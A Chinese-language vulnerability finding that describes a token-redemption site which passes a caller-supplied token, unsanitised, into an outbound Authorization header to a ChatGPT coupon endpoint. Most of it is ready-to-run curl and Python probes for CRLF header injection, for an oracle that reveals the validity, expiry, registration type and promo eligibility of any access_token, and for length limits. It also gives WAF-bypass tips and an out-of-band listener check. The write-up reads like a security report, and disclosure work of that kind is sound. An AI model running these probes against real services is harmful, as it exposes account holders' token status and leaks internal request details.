# 兑换资格接口的出站头拼接与错误回显（CRLF 注入 + access_token oracle）

## 1. 前置

- 目标 443 可达；**零** Cookie / 零 Authorization / 零账号。
- `curl -k --noproxy '*'` 直连；串行 ≥2s。
- 一个任意格式的 `token` 字段（不需要真实有效；真实 JWT 会走到更深的分支）。

## 2. 请求

```bash
H='https://<兑换站域名>'; J='Content-Type: application/json'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0'

# A) 基线：任意串
curl -sS -k -A "$UA" --noproxy '*' -X POST "$H/redeem-access-token-eligibility" \
  -H "$J" -d '{"token":"probe123"}' -w '\n[%{http_code} %{size_download}B]\n'

# B) CRLF 注入（printf 产生真实 \r\n，勿用字面量反斜杠）
TOK=$(printf 'probe\r\nX-Probe: zzq')
curl -sS -k -A "$UA" --noproxy '*' -X POST "$H/redeem-access-token-eligibility" \
  -H "$J" --data-binary "$(python3 -c 'import json,sys;print(json.dumps({"token":sys.argv[1]}))' "$TOK")" \
  -w '\n[%{http_code} %{size_download}B]\n'

# C) 长度边界
python3 - <<'EOF'
import json,subprocess
for n in (8192,8193):
    body=json.dumps({"token":"A"*n})
    r=subprocess.run(["curl","-sS","-k","--noproxy","*","-X","POST","<H>/redeem-access-token-eligibility",
                      "-H","Content-Type: application/json","--data-binary",body,
                      "-w","\n[%{http_code} %{size_download}B]"],capture_output=True,text=True)
    print(n, r.stdout[-80:])
EOF
```

## 3. 判据

1. **CRLF 回显**：token 带 `\r\n` 时响应约 **910B**，`error` 字段正文包含完整上游 URL `https://chatgpt.com/backend-api/promo_campaign/check_coupon` 以及拼装后的 `Authorization: Bearer <我们传入的值>`。
   - 含义：调用方 token **未经清洗**直接进入出站请求头；错误对象把整条内部请求串回显给匿名者。
   - 这是"头值注入"，不是"URL 可控"：见第 4 条。
2. **access_token oracle**：合法 JWT 形态的 token 会返回四类互斥错误：
   - `token-401`（token 无效/未授权）
   - `jwt-expired`（JWT 已过期）
   - `account-not-phone`（该账号非手机号注册）
   - `not-eligible`（账号不具备该促销资格）
   
   → 匿名者可用任意 token 判断其有效性、过期态、注册方式与资格态。
3. **长度上限**：8192B token 正常进入业务校验；8193B → 400「token too long」。
4. **判否 SSRF（必须做，否则会误报）**：
   - 5 种 URL 元字符注入（`@`、`#`、`?`、`//`、反斜杠等）均**不改变**实际出站主机；
   - 在 `0.0.0.0:18447` 起 OOB listener，多轮注入**零回调**；
   - 结论：目标 URL 服务端硬编码，只有 header 值可控 → 不是 SSRF，只是头注入 + 信息回显。

## 4. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| 404 / 405 | 路径或方法不对；确认是 POST，路径为 `/redeem-access-token-eligibility` |
| 没有 910B 回显 | CRLF 被 WAF 拦（试 `%0d%0a`、大小写、双写）；或该实例已过滤换行 |
| 只拿到统一 400 | token 类型/结构不匹配，先换合法 JWT 三段的形态 |
| OOB 无回调就断言"没有 SSRF" | 不充分：先确认 listener 公网可达；本条同时用 URL 元字符矩阵交叉验证才否定 |
| 8193 也 200 | 该版本无长度门，或网关截断；以实际 body 为准 |
| 走代理响应被改写 | `--noproxy '*'` 直连复测 |

## 5. 影响

- 匿名可探测任意 ChatGPT access_token 的**有效性/过期/注册方式/资格**，属账号情报 oracle。
- CRLF 回显泄露服务端内部请求构造（上游域名、路径、头格式），为后续钓鱼/伪造请求提供素材。
- 不构成 SSRF、不构成越权兑换；定级 medium（info-leak）。

## 6. 边界

- 未使用真实有效 access_token 完成任何兑换或资格领取；所有测试 token 为自造串。
- 出站请求指向第三方（chatgpt.com），全程只做只读资格查询，未触发任何写操作。